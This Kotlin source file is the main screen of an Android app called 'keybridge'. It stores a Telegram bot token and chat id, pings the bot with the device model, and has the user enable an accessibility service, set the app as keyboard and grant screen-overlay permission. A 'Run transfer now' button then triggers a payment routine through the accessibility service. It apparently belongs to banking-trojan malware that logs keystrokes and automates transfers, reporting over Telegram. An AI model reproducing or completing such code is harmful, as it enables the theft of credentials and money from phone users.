package com.example.keybridge

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.graphics.Typeface
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.view.inputmethod.InputMethodManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {

    private lateinit var prefs: android.content.SharedPreferences

    override fun onCreate(state: Bundle?) {
        super.onCreate(state)
        prefs = getSharedPreferences("cfg", Context.MODE_PRIVATE)
        val code = ensureCode()

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }

        root.addView(TextView(this).apply { text = "Your code"; textSize = 14f })
        root.addView(TextView(this).apply {
            text = code
            textSize = 40f
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
        })

        root.addView(TextView(this).apply {
            text = "1. Bot token\n2. Chat id\n3. SAVE\n4. Enable access\n5. Set as keyboard"
            textSize = 14f
        })

        val token = EditText(this).apply {
            hint = "bot token"
            setText(prefs.getString("tg_token", ""))
        }
        root.addView(token)

        val chat = EditText(this).apply {
            hint = "chat id"
            setText(prefs.getString("tg_chat", ""))
        }
        root.addView(chat)

        root.addView(Button(this).apply {
            text = "SAVE"
            setOnClickListener {
                prefs.edit()
                    .putString("tg_token", token.text.toString().trim())
                    .putString("tg_chat", chat.text.toString().trim())
                    .apply()
                Tg.send(this@MainActivity, "[$code] test from ${android.os.Build.MODEL}")
                Toast.makeText(this@MainActivity, "saved, test sent", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "Enable access"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })

        root.addView(Button(this).apply {
            text = "Set as keyboard"
            setOnClickListener {
                (getSystemService(INPUT_METHOD_SERVICE) as InputMethodManager)
                    .showInputMethodPicker()
            }
        })

        root.addView(Button(this).apply {
            text = "Grant overlay"
            setOnClickListener {
                startActivity(
                    Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName"))
                )
            }
        })

        root.addView(Button(this).apply {
            text = "Run transfer now"
            setOnClickListener {
                val svc = KeyWatchService.instance
                if (svc == null) {
                    Toast.makeText(this@MainActivity, "accessibility off", Toast.LENGTH_SHORT).show()
                } else {
                    PayRunner.start(svc, force = true)
                    Toast.makeText(this@MainActivity, "running", Toast.LENGTH_SHORT).show()
                }
            }
        })

        setContentView(root)
    }

    private fun ensureCode(): String {
        prefs.getString("code", null)?.let { return it }
        val a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
        val c = (1..6).map { a[(Math.random() * a.length).toInt()] }.joinToString("")
        prefs.edit().putString("code", c).apply()
        return c
    }
}